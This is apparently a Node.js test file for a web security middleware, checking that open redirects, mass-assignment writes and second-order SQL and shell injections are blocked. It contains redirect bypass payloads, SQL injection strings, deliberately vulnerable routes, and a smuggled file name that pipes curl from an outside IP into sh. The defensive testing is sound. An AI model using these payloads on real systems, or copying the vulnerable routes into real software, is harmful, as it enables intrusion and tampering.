'use strict';
// Open redirect, mass assignment and second-order injection. The attack lists follow the published
// testing guides (OWASP WSTG client-side URL redirect, OWASP Mass Assignment cheat sheet, CWE-601 and
// CWE-915 bypass lists); every attack has a legitimate twin that must pass untouched.
// Payloads are inert: no redirect is followed, nothing leaves the machine, blocked statements never run.
const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const express = require('express');
const { DatabaseSync } = require('node:sqlite');
const wiqa = require('..');
const redirect = require('../lib/redirect');
const mass = require('../lib/mass');
const { columnValues } = require('../lib/sql-write');
const { RequestInputs, run } = require('../lib/context');
const command = require('../lib/guards/command');
const mongo = require('../lib/guards/mongo');

const quiet = { warn() {}, error() {}, info() {} };

async function serve(app, fn) {
  const server = http.createServer(app);
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  try { return await fn(`http://127.0.0.1:${server.address().port}`); } finally { server.close(); }
}

const get = (url) => fetch(url, { redirect: 'manual' });
const post = (url, body) => fetch(url, { method: 'POST', redirect: 'manual', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });

// ---------------------------------------------------------------- open redirect

function redirectApp(options = {}) {
  const app = express();
  app.use(wiqa.express({ mode: 'block', logger: quiet, ...options }));
  app.get('/login', (req, res) => res.redirect(req.query.next || '/'));
  app.get('/go', (req, res) => res.redirect(`https://${req.query.domain}/welcome`)); // host built from input
  app.get('/raw', (req, res) => { res.writeHead(302, { Location: req.query.to }); res.end(); });
  app.get('/pay', (req, res) => res.redirect('https://pay.example.com/checkout')); // the app's own choice
  app.get('/partner', (req, res) => res.redirect('https://pay.partner.org/checkout'));
  return app;
}

const ATTACKS = [
  'https://evil.com', 'http://evil.com/login', '//evil.com', '///evil.com', '/\\evil.com', '\\/evil.com', '\\\\evil.com',
  'https:/\\evil.com', 'https:evil.com', 'https://127.0.0.1@evil.com',
  'https://good.com.evil.com/', 'HTTPS://EVIL.COM', '//evil.com/%2F..', 'https://evil.com#@127.0.0.1',
];

test('open redirect: every published bypass form is refused', async () => {
  await serve(redirectApp(), async (url) => {
    for (const next of ATTACKS) {
      const res = await get(`${url}/login?next=${encodeURIComponent(next)}`);
      assert.equal(res.status, 403, `${JSON.stringify(next)} -> ${res.status} ${res.headers.get('location')}`);
    }
    assert.equal((await get(`${url}/go?domain=evil.com`)).status, 403);
    assert.equal((await get(`${url}/raw?to=${encodeURIComponent('//evil.com')}`)).status, 403);
  });
});

test('open redirect: javascript: and data: targets from the user are refused', async () => {
  await serve(redirectApp(), async (url) => {
    for (const next of ['javascript:alert(1)', 'JavaScript:alert(1)', '\tjavascript:alert(1)', 'data:text/html,<b>x</b>']) {
      assert.equal((await get(`${url}/raw?to=${encodeURIComponent(next)}`)).status, 403, next);
    }
  });
});

test('open redirect: own pages, own host, the app\'s own external links and allowed hosts pass', async () => {
  await serve(redirectApp({ redirectHosts: ['.partner.org'] }), async (url) => {
    const own = new URL(url).host;
    for (const next of ['/dashboard', '/orders?id=5&tab=items', 'profile', `http://${own}/settings`, '/search?q=https://evil.com',
      'https://shop.partner.org/cart', 'https://partner.org']) {
      const res = await get(`${url}/login?next=${encodeURIComponent(next)}`);
      assert.equal(res.status, 302, `${next} -> ${res.status}`);
    }
    assert.equal((await get(`${url}/pay`)).status, 302);
    assert.equal((await get(`${url}/partner?note=${encodeURIComponent('pay.partner.org')}`)).status, 302,
      'a fixed external site the app sends people to is listed in redirectHosts');
  });
});

test('open redirect: back to the page the visitor came from passes, and hides nothing', async () => {
  const app = express();
  app.use(wiqa.express({ mode: 'block', logger: quiet }));
  app.get('/back', (req, res) => res.redirect(req.get('referer')));
  app.get('/login', (req, res) => res.redirect(req.query.next));
  const headers = { referer: 'https://accounts.example/OAuth?for=Shop' };
  await serve(app, async (url) => {
    assert.equal((await fetch(`${url}/back`, { headers, redirect: 'manual' })).status, 302);
    assert.equal((await fetch(`${url}/login?next=${encodeURIComponent(headers.referer)}`, { headers, redirect: 'manual' })).status, 403);
  });
});

test('a value the address names is the user\'s, though a header or a cookie repeats it', () => {
  const { collect } = require('../lib/context');
  const url = 'http://billing.internal/x';
  const sent = collect({ query: { url }, path: '/', headers: { referer: url, cookie: `a=${url}`, 'x-tenant': 'Acme' } });
  assert.deepEqual([...sent.headerValues], ['Acme', 'acme']);
  const late = collect({ path: '/', headers: { referer: url } });
  assert.ok(late.headerValues.has(url));
  late.merge(collect({ body: { url } }));
  assert.ok(!late.headerValues.has(url));
});

test('open redirect: monitor mode logs it and lets the redirect through', async () => {
  const lines = [];
  const app = express();
  app.use(wiqa.express({ mode: 'monitor', logger: { ...quiet, warn: (l) => lines.push(l) } }));
  app.get('/login', (req, res) => res.redirect(req.query.next));
  await serve(app, async (url) => {
    assert.equal((await get(`${url}/login?next=${encodeURIComponent('//evil.com')}`)).status, 302);
  });
  assert.ok(lines.some((l) => l.includes('open-redirect')));
});

test('open redirect: judged the way browsers read the address (unit)', () => {
  const inputs = new RequestInputs('/x');
  inputs.ownHosts = redirect.ownHosts({ host: 'bank.com' });
  const verdict = (loc, typed = loc) => { inputs.strings = [typed]; return redirect.judge(loc, inputs, [])?.detail || null; };
  assert.equal(verdict('/\\evil.com'), 'other-site');
  assert.equal(verdict('https://bank.com@evil.com'), 'other-site');
  assert.equal(verdict('/\t/evil.com'), 'other-site', 'browsers drop tabs and new lines inside an address');
  assert.equal(verdict('/%09/evil.com'), null, 'an encoded tab is kept by the browser: a path on this site');
  assert.equal(verdict('https://bank.com/next'), null);
  assert.equal(verdict('https://BANK.com:443/x'), null);
  assert.equal(verdict('/evil.com'), null, 'a path that only looks like a host stays on the site');
  assert.equal(verdict('https://other.com', 'hello'), null, 'a host the user never typed is the app\'s choice');
});

// ---------------------------------------------------------------- mass assignment

function accountsApp(options) {
  const db = new DatabaseSync(':memory:');
  db.exec('CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT, email TEXT, role TEXT DEFAULT \'user\', is_admin INTEGER DEFAULT 0, balance INTEGER DEFAULT 0)');
  const app = express();
  app.use(express.json());
  app.use(wiqa.express({ logger: quiet, ...options }));
  // vulnerable: every field the client sent is saved
  app.post('/register', (req, res) => {
    const cols = Object.keys(req.body);
    db.prepare(`INSERT INTO users (${cols.join(', ')}) VALUES (${cols.map(() => '?').join(', ')})`).run(...Object.values(req.body));
    res.json({ ok: true });
  });
  // safe: the server decides the role
  app.post('/signup', (req, res) => {
    db.prepare('INSERT INTO users (name, email, role) VALUES (?, ?, ?)').run(req.body.name, req.body.email, 'user');
    res.json({ ok: true });
  });
  // vulnerable update through a hand-built SET list
  app.post('/profile', (req, res) => {
    const sets = Object.entries(req.body).map(([k, v]) => `${k} = ${typeof v === 'number' ? v : `'${String(v).replaceAll("'", "''")}'`}`);
    db.exec(`UPDATE users SET ${sets.join(', ')} WHERE id = 1`);
    res.json({ ok: true });
  });
  return { app, db };
}

test('mass assignment: privileged fields the client added are refused in block mode', async () => {
  const { app, db } = accountsApp({ mode: 'block', massAssignment: 'block' });
  await serve(app, async (url) => {
    assert.equal((await post(`${url}/register`, { name: 'a', email: 'a@x.co', role: 'admin' })).status, 403);
    assert.equal((await post(`${url}/register`, { name: 'b', email: 'b@x.co', is_admin: 1 })).status, 403);
    assert.equal((await post(`${url}/register`, { name: 'c', email: 'c@x.co', isAdmin: true })).status, 500,
      'isAdmin is not a column here: the database refuses it, and no privileged column was written');
    assert.equal((await post(`${url}/profile`, { name: 'd', balance: 99999 })).status, 403);
    assert.equal((await post(`${url}/profile`, { name: 'e', ROLE: 'admin' })).status, 403);
    assert.equal(db.prepare("SELECT count(*) AS n FROM users WHERE role = 'admin' OR is_admin = 1").get().n, 0);
  });
});

test('mass assignment: ordinary fields, and a role the server sets itself, pass', async () => {
  const { app, db } = accountsApp({ mode: 'block', massAssignment: 'block' });
  await serve(app, async (url) => {
    assert.equal((await post(`${url}/register`, { name: 'f', email: 'f@x.co' })).status, 200);
    assert.equal((await post(`${url}/signup`, { name: 'g', email: 'g@x.co', role: 'admin' })).status, 200,
      'the client asked for admin, the server wrote user: nothing reached the database');
    assert.equal((await post(`${url}/profile`, { name: 'h', email: 'h@x.co' })).status, 200);
  });
  assert.equal(db.prepare("SELECT role FROM users WHERE name = 'g'").get().role, 'user');
});

test('mass assignment: logged by default, never blocked', async () => {
  const lines = [];
  const { app } = accountsApp({ mode: 'block', logger: { ...quiet, warn: (l) => lines.push(l) } });
  await serve(app, async (url) => {
    assert.equal((await post(`${url}/register`, { name: 'i', email: 'i@x.co', role: 'admin' })).status, 200);
  });
  assert.ok(lines.some((l) => l.includes('mass-assignment') && l.includes('role')));
});

test('mass assignment: MongoDB $set and insertOne reject request fields', async () => {
  class Collection {
    constructor() { this.collectionName = 'users'; }
    updateOne() { return Promise.resolve({ acknowledged: true }); }
    insertOne() { return Promise.resolve({ acknowledged: true }); }
  }
  mongo.patchCollectionClass(Collection);
  const users = new Collection();
  const inputs = (body) => Object.assign(new RequestInputs('/me'), { mode: 'block', massAssignment: 'block', massBody: body });
  const attack = { name: 'x', isAdmin: true, emailVerified: true };
  await assert.rejects(run(inputs(attack), () => users.updateOne({ _id: 1 }, { $set: attack })), { name: 'WiqaBlocked' });
  await assert.rejects(run(inputs(attack), () => users.insertOne({ ...attack })), { name: 'WiqaBlocked' });
  await assert.rejects(run(inputs({ profile: { role: 'admin' } }), () => users.updateOne({ _id: 1 }, { $set: { 'profile.role': 'admin' } })), { name: 'WiqaBlocked' });
  await run(inputs(attack), () => users.updateOne({ _id: 1 }, { $set: { name: attack.name } }));
  await run(inputs(attack), () => users.insertOne({ name: 'x', isAdmin: false }));
  const admin = inputs(attack);
  admin.admin = true;
  await run(admin, () => users.updateOne({ _id: 1 }, { $set: attack }));
});

test('mass assignment: columns and values are read from both bound and literal statements (unit)', () => {
  assert.deepEqual(columnValues('INSERT INTO "users" ("id","name","role") VALUES (DEFAULT,$1,$2) RETURNING *', ['ali', 'admin']),
    [['id', 'DEFAULT'], ['name', 'ali'], ['role', 'admin']]);
  assert.deepEqual(columnValues("UPDATE `users` SET `name`=?,`is_admin`=? WHERE `id` = ?", ['x', 1, 5]), [['name', 'x'], ['is_admin', 1]]);
  assert.deepEqual(columnValues("insert into u (name, role) values ('O''Brien, Jr', 'user')"), [['name', "O'Brien, Jr"], ['role', 'user']]);
});

// ---------------------------------------------------------------- second-order injection

function notesApp() {
  const db = new DatabaseSync(':memory:');
  db.exec('CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT); CREATE TABLE orders (owner TEXT, item TEXT);');
  db.exec("INSERT INTO orders VALUES ('ali', 'book'), ('mona', 'pen'), ('O''Brien', 'cup')");
  const app = express();
  app.use(express.json());
  app.use(wiqa.express({ mode: 'block', logger: quiet }));
  // step 1, safe on its own: the name is stored with a bound parameter
  app.post('/users', (req, res) => {
    const { lastInsertRowid } = db.prepare('INSERT INTO users (name) VALUES (?)').run(req.body.name);
    res.json({ id: Number(lastInsertRowid) });
  });
  // step 2, the bug: the stored name is read back and pasted into a query by hand
  app.get('/users/:id/orders', (req, res) => {
    const user = db.prepare('SELECT name FROM users WHERE id = ?').get(Number(req.params.id));
    res.json(db.prepare(`SELECT item FROM orders WHERE owner = '${user.name}'`).all().map((r) => r.item));
  });
  // the same read used correctly
  app.get('/users/:id/orders-safe', (req, res) => {
    const user = db.prepare('SELECT name FROM users WHERE id = ?').get(Number(req.params.id));
    res.json(db.prepare('SELECT item FROM orders WHERE owner = ?').all(user.name).map((r) => r.item));
  });
  return app;
}

test('second-order: an injection saved earlier is stopped when the app reuses it', async () => {
  await serve(notesApp(), async (url) => {
    const saved = await (await post(`${url}/users`, { name: "x' OR '1'='1" })).json();
    assert.ok(saved.id, 'storing it is harmless: bound parameter');
    const res = await get(`${url}/users/${saved.id}/orders`);
    assert.equal(res.status, 403, 'the stored text changed the second query');
    const union = await (await post(`${url}/users`, { name: "x' UNION SELECT name FROM users--" })).json();
    assert.equal((await get(`${url}/users/${union.id}/orders`)).status, 403);
  });
});

test('second-order: a stored name padded past any length is still caught', async () => {
  await serve(notesApp(), async (url) => {
    const saved = await (await post(`${url}/users`, { name: `${'a'.repeat(10_000)}' OR '1'='1` })).json();
    assert.equal((await get(`${url}/users/${saved.id}/orders`)).status, 403);
  });
});

test('second-order: stored names with quotes, used safely or harmlessly, pass', async () => {
  await serve(notesApp(), async (url) => {
    const ali = await (await post(`${url}/users`, { name: 'ali' })).json();
    assert.deepEqual(await (await get(`${url}/users/${ali.id}/orders`)).json(), ['book']);
    const obrien = await (await post(`${url}/users`, { name: "O'Brien" })).json();
    assert.deepEqual(await (await get(`${url}/users/${obrien.id}/orders-safe`)).json(), ['cup']);
    const arabic = await (await post(`${url}/users`, { name: 'محمد; أحمد' })).json();
    assert.equal((await get(`${url}/users/${arabic.id}/orders-safe`)).status, 200);
  });
});

test('second-order: a saved file name used in a shell command is stopped', () => {
  const inputs = new RequestInputs('/export');
  inputs.mode = 'block';
  inputs.stored = new Set(['report.pdf; curl http://198.51.100.7/x | sh']);
  assert.throws(() => run(inputs, () => command.checkShell('zip out.zip report.pdf; curl http://198.51.100.7/x | sh')), { name: 'WiqaBlocked' });
  const safe = new RequestInputs('/export');
  safe.mode = 'block';
  safe.stored = new Set(["it's mine.pdf"]);
  run(safe, () => command.checkShell("zip out.zip 'it'\\''s mine.pdf'"));
});
